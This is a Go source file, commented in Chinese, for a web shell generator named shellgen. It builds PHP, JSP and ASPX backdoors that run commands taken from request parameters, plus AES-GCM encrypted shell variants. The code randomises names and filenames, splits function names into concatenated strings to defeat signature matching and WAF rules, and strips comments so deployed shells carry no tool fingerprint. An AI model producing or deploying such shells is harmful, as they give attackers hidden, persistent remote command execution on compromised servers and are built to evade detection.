// Package shellgen 是 WebShell 生成器：明文多变体一句话马 + 加密马。
//
// 两条路线，用途不同：
//   - 明文马（GeneratePlain）：直接配现有台账的 {cmd}/{b64} 模板即可用，
//     不需要配套驱动。多变体覆盖 PHP/JSP/ASPX，函数名/参数名/变量名全部随机化，
//     可选把函数名拆成字符串拼接（躲静态特征串匹配）。
//   - 加密马（GenerateEnc）：AES-256-GCM 会话加密，请求/响应同构 JSON 帧，
//     配套驱动见 enc 包。静态特征最小，但需要平台侧驱动才能通信。
//
// 反指纹原则：每份马体的密钥、标识符、文件名全部运行时随机；模板不含任何
// 目标相关常量。
package shellgen

import (
	"bytes"
	"crypto/rand"
	"crypto/sha256"
	"embed"
	"encoding/base64"
	"encoding/hex"
	"fmt"
	"sort"
	"strings"
	"text/template"
)

//go:embed shelltpl/*.tpl
var tplFS embed.FS

// Generated 是一份生成好的马。
type Generated struct {
	Lang       string `json:"lang"`        // php / jsp / aspx / phpenc / jspenc
	Filename   string `json:"filename"`    // 建议文件名（随机化）
	Content    string `json:"content"`     // 马体全文
	Param      string `json:"param"`       // 明文马的参数名（登记时写进模板）
	KeyB64     string `json:"key_b64"`     // 加密马会话密钥
	KeyDigest  string `json:"key_digest"`  // sha256(key)[:16]，审计对照
	Mode       string `json:"mode"`        // 加密模式（加密马）
	Register   string `json:"register,omitempty"` // 登记提示
	Note       string `json:"note,omitempty"`
}

const identLetters = "abcdefghijklmnopqrstuvwxyz"
const identAlnum = identLetters + "0123456789"

func randIdent(n int) string {
	if n < 3 {
		n = 3
	}
	b := make([]byte, n)
	_, _ = rand.Read(b)
	var sb strings.Builder
	sb.WriteByte(identLetters[int(b[0])%len(identLetters)])
	for i := 1; i < n; i++ {
		sb.WriteByte(identAlnum[int(b[i])%len(identAlnum)])
	}
	return sb.String()
}

var namePrefixes = []string{"cache", "sys", "img", "db", "conf", "util", "lib", "api", "log", "tmp"}

func randFilename(ext string) string {
	b := make([]byte, 3)
	_, _ = rand.Read(b)
	return fmt.Sprintf("%s_%s.%s", namePrefixes[int(b[0])%len(namePrefixes)], hex.EncodeToString(b[1:]), ext)
}

// phpVariants 是 PHP 明文马的执行函数变体。前七个是直接调用，最后两个是
// 双参数动态调用——函数名由请求参数给，马体里不出现任何执行函数字面量，
// 静态查杀和基于「危险函数名」的 WAF 规则都摸不到。
var phpVariants = []string{"system", "exec", "shell_exec", "passthru", "popen", "proc_open", "backtick", "dynamic", "callback"}

// GeneratePlain 生成明文一句话马。
//   lang: php / jsp / aspx
//   variant: 留空按语言取默认；PHP 可指定 system/exec/shell_exec/passthru/popen/proc_open/backtick
//   useB64: true 则参数值按 base64 解码后再执行（登记时 encoding=base64，模板用 {b64}）
//   obfuscate: 函数名拆成字符串拼接（PHP 有效，其余忽略）
func GeneratePlain(lang, variant string, useB64, obfuscate bool) (*Generated, error) {
	lang = strings.ToLower(strings.TrimSpace(lang))
	param := randIdent(6)
	v := randIdent(5)
	switch lang {
	case "php":
		if variant == "" {
			variant = "system"
		}
		variant = strings.ToLower(variant)
		valid := false
		for _, x := range phpVariants {
			if x == variant {
				valid = true
				break
			}
		}
		if !valid {
			return nil, fmt.Errorf("不支持的 php 变体 %q（可选 %s）", variant, strings.Join(phpVariants, "/"))
		}
		fn := variant
		// 混淆必须把函数名落到变量上再调用：PHP 把 'a'.'b'($x) 解析成
		// 'a' . ('b'($x))，直接拼接字面量当函数名会调用到错误的目标。
		fv := randIdent(4)
		fnExpr := "'" + fn + "'"
		if obfuscate && fn != "backtick" {
			fnExpr = splitLiteral(fn)
		}
		arg := "$_" + "POST['" + param + "']"
		if useB64 {
			arg = "base64_decode(" + arg + ")"
		}
		pre := fmt.Sprintf("$%s=%s;$%s=%s;", fv, fnExpr, v, arg)
		var body string
		switch variant {
		case "system", "passthru":
			body = fmt.Sprintf("<?php %s$%s($%s);?>", pre, fv, v)
		case "exec":
			body = fmt.Sprintf("<?php %s$o=array();$%s($%s,$o);echo implode(\"\\n\",$o);?>", pre, fv, v)
		case "shell_exec":
			body = fmt.Sprintf("<?php %secho $%s($%s);?>", pre, fv, v)
		case "popen":
			body = fmt.Sprintf("<?php %s$h=$%s($%s,'r');while(!feof($h)){echo fread($h,4096);}pclose($h);?>", pre, fv, v)
		case "proc_open":
			body = fmt.Sprintf("<?php %s$d=array(1=>array('pipe','w'),2=>array('pipe','w'));$p=$%s($%s,$d,$pi);echo stream_get_contents($pi[1]);echo stream_get_contents($pi[2]);proc_close($p);?>", pre, fv, v)
		case "backtick":
			body = fmt.Sprintf("<?php %secho `$%s`;?>", pre, v)
		case "dynamic", "callback":
			// 双参数型：body_template 里第一个参数写死执行函数名，第二个才是命令。
			// 马体里没有任何 system/exec 之类的字面量，只有 $_POST 变量间接调用。
			fp := randIdent(4)
			ap := randIdent(5)
			fArg := "$_" + "POST['" + fp + "']"
			aArg := "$_" + "POST['" + ap + "']"
			if useB64 {
				aArg = "base64_decode(" + aArg + ")"
			}
			if variant == "dynamic" {
				body = fmt.Sprintf("<?php %s(%s);?>", fArg, aArg)
			} else {
				cv := randIdent(4)
				cExpr := "'call_user_func'"
				if obfuscate {
					cExpr = splitLiteral("call_user_func")
				}
				body = fmt.Sprintf("<?php $%s=%s;$%s(%s,%s);?>", cv, cExpr, cv, fArg, aArg)
			}
			return &Generated{
				Lang: "php", Filename: randFilename("php"), Content: body, Param: ap,
				Register: fmt.Sprintf(`webshell_save({"url":"http://<目标>/<路径>/<文件名>","method":"POST","body_template":"%s=system&%s={%s}","encoding":"%s","kind":"php"})`,
					fp, ap, map[bool]string{true: "b64", false: "cmd"}[useB64], map[bool]string{true: "base64", false: "raw"}[useB64]),
				Note: fmt.Sprintf("双参数动态马：%s 填执行函数名（system/passthru/shell_exec 按目标禁用情况换），%s 填命令。"+
					"命令含 & 空格 引号 等特殊字符时必须用 b64=true 生成，否则 form 编码会把命令截断。", fp, ap),
			}, nil
		}
		return &Generated{
			Lang: "php", Filename: randFilename("php"), Content: body, Param: param,
			Register: fmt.Sprintf(`webshell_save({"url":"http://<目标>/<路径>/<文件名>","method":"POST","body_template":"%s={%s}","encoding":"%s","kind":"php"})`,
				param, map[bool]string{true: "b64", false: "cmd"}[useB64], map[bool]string{true: "base64", false: "raw"}[useB64]),
			Note: "明文马：上传后按 register 提示登记即可执行。",
		}, nil
	case "jsp":
		p := randIdent(6)
		// 用 ProcessBuilder + redirectErrorStream：Runtime.exec 有两个坑——
		// stderr 不读会丢错误信息，stdout/stderr 分开读在缓冲满时会死锁。
		// readLine 也不行，它吃掉换行并把多行输出压平。按字节整段写回。
		body := fmt.Sprintf(`<%%@ page contentType="text/plain;charset=UTF-8" pageEncoding="UTF-8" import="java.util.*,java.io.*"%%><%%String c=request.getParameter("%s");ProcessBuilder b=new ProcessBuilder("/bin/sh","-c",c);b.redirectErrorStream(true);Process p=b.start();InputStream i=p.getInputStream();byte[] u=new byte[4096];int n;while((n=i.read(u))>0){out.write(new String(u,0,n,"UTF-8"));}p.waitFor();%%>`, p)
		return &Generated{
			Lang: "jsp", Filename: randFilename("jsp"), Content: body, Param: p,
			Register: fmt.Sprintf(`webshell_save({"url":"http://<目标>/<路径>/<文件名>.jsp","method":"POST","body_template":"%s={cmd}","encoding":"raw","kind":"jsp"})`, p),
			Note:     "JSP 明文马：需要容器把参数按 form 解析（Content-Type: application/x-www-form-urlencoded）。",
		}, nil
	case "aspx":
		p := randIdent(6)
		body := fmt.Sprintf(`<%%@ Page Language="C#"%%><%% System.Diagnostics.ProcessStartInfo i=new System.Diagnostics.ProcessStartInfo("cmd.exe","/c "+Request["%s"]);i.RedirectStandardOutput=true;i.UseShellExecute=false;var p=System.Diagnostics.Process.Start(i);Response.Write(p.StandardOutput.ReadToEnd());p.WaitForExit();%%>`, p)
		return &Generated{
			Lang: "aspx", Filename: randFilename("aspx"), Content: body, Param: p,
			Register: fmt.Sprintf(`webshell_save({"url":"http://<目标>/<路径>/<文件名>.aspx","method":"POST","body_template":"%s={cmd}","encoding":"raw","kind":"aspx","os":"windows"})`, p),
		}, nil
	}
	return nil, fmt.Errorf("不支持的语言 %q（php/jsp/aspx）", lang)
}

// splitLiteral 把标识符拆成多段单引号拼接：system → 'sys'.'tem'
// 目的只有一个：抹掉整串函数名的静态特征，语义完全不变。
func splitLiteral(s string) string {
	if len(s) < 4 {
		return "'" + s + "'"
	}
	var b [1]byte
	_, _ = rand.Read(b[:])
	parts := 2 + int(b[0])%2
	if parts > len(s)-1 {
		parts = len(s) - 1
	}
	cuts := map[int]bool{}
	for len(cuts) < parts-1 {
		var c [1]byte
		_, _ = rand.Read(c[:])
		cuts[1+int(c[0])%(len(s)-1)] = true
	}
	var pts []int
	for p := range cuts {
		pts = append(pts, p)
	}
	sort.Ints(pts)
	var segs []string
	prev := 0
	for _, p := range pts {
		segs = append(segs, "'"+s[prev:p]+"'")
		prev = p
	}
	segs = append(segs, "'"+s[prev:]+"'")
	return strings.Join(segs, ".")
}

// tplIdentNames 是两份加密马模板用到的全部占位（KeyB64 单独处理）。
var tplIdentNames = []string{
	"VKey", "VMethods", "VMode", "VResp", "VPlain", "VJson", "VReq", "VOp",
	"VCode", "VT", "VData", "VFlag", "VR",
	"FDec", "FEnc", "FFrame", "FUnframe",
	"FK", "FG", "FBody", "VOut", "VErr", "VOk", "VRaw", "VP", "VB", "VI",
	"VBuf", "VN", "VF", "VFI", "VFO",
}

// GenerateEnc 生成加密马。
//   lang: php / jsp
//   obfuscate: 仅 PHP 生效，拆密钥/算法名/域分隔串字面量
func GenerateEnc(lang string, obfuscate bool) (*Generated, error) {
	lang = strings.ToLower(strings.TrimSpace(lang))
	var tplPath, mode, ext string
	switch lang {
	case "php":
		tplPath, mode, ext = "shelltpl/php_enc.php.tpl", "auto:gcm|cbc", "php"
	case "jsp":
		tplPath, mode, ext = "shelltpl/jsp_enc.jsp.tpl", "gcm", "jsp"
	default:
		return nil, fmt.Errorf("加密马只支持 php/jsp，实际 %q", lang)
	}
	raw, err := tplFS.ReadFile(tplPath)
	if err != nil {
		return nil, fmt.Errorf("读取模板失败: %w", err)
	}
	key := make([]byte, 32)
	if _, err := rand.Read(key); err != nil {
		return nil, fmt.Errorf("密钥生成失败: %w", err)
	}
	keyB64 := base64.StdEncoding.EncodeToString(key)
	fields := map[string]string{"KeyB64": keyB64}
	used := map[string]bool{}
	for _, name := range tplIdentNames {
		if _, ok := fields[name]; ok {
			continue
		}
		id := randIdent(9)
		for used[id] {
			id = randIdent(9)
		}
		used[id] = true
		fields[name] = id
	}
	t, err := template.New("shell").Option("missingkey=error").Parse(string(raw))
	if err != nil {
		return nil, fmt.Errorf("模板解析失败: %w", err)
	}
	var buf bytes.Buffer
	if err := t.Execute(&buf, fields); err != nil {
		return nil, fmt.Errorf("模板渲染失败: %w", err)
	}
	content := buf.String()
	// 注释只服务于开发期审计，落到目标上的马不能带它们：
	// 「POJUN 加密马 / 协议说明」这类中文注释本身就是最强指纹，任何一个人
	// 拿到文件就知道这是什么、哪个工具生成的。生成即剥离。
	content = stripComments(content, lang)
	if obfuscate && lang == "php" {
		content = obfuscatePHP(content, keyB64)
	}
	digest := sha256.Sum256(key)
	fn := randFilename(ext)
	return &Generated{
		Lang: lang + "enc", Filename: fn, Content: content,
		KeyB64: keyB64, KeyDigest: hex.EncodeToString(digest[:])[:16], Mode: mode,
		Register: fmt.Sprintf(`webshell_save({"url":"http://<目标>/<路径>/%s","kind":"%senc","secret":"%s","encoding":"raw"})`,
			fn, lang, keyB64),
		Note: "加密马：请求体为 base64(nonce||ciphertext||tag)，配套驱动自动处理；secret 必填。",
	}, nil
}

// stripComments 去掉生成物里的整行注释与独立块注释。
// 只在「行首（trim 后）」识别注释起始：模板里的注释都是独立成行的，
// 这个约束足以覆盖全部形态，同时绝不会误伤字符串里的 // 或 /*
// （例如 http://、/bin/sh、正则片段）。
func stripComments(src, lang string) string {
	lines := strings.Split(src, "\n")
	out := make([]string, 0, len(lines))
	inBlock := false
	for _, ln := range lines {
		t := strings.TrimSpace(ln)
		if inBlock {
			if strings.Contains(t, "*/") {
				inBlock = false
			}
			continue
		}
		if strings.HasPrefix(t, "/*") {
			if !strings.Contains(t, "*/") {
				inBlock = true
			}
			continue
		}
		if strings.HasPrefix(t, "//") {
			continue
		}
		if lang == "php" && strings.HasPrefix(t, "#") {
			continue
		}
		out = append(out, ln)
	}
	return strings.Join(out, "\n")
}

// obfuscatePHP 把高特征字面量拆成拼接。只做等价改写，不做 eval/gzinflate 套娃
// ——后者是签名库首要命中点，收益为负。
func obfuscatePHP(src, keyB64 string) string {
	literals := []string{keyB64, "aes-256-gcm", "aes-256-cbc", "pojun-enc-v1", "pojun-mac-v1", "php://input"}
	sort.Slice(literals, func(i, j int) bool { return len(literals[i]) > len(literals[j]) })
	for _, lit := range literals {
		src = strings.ReplaceAll(src, "'"+lit+"'", splitLiteral(lit))
	}
	return src
}
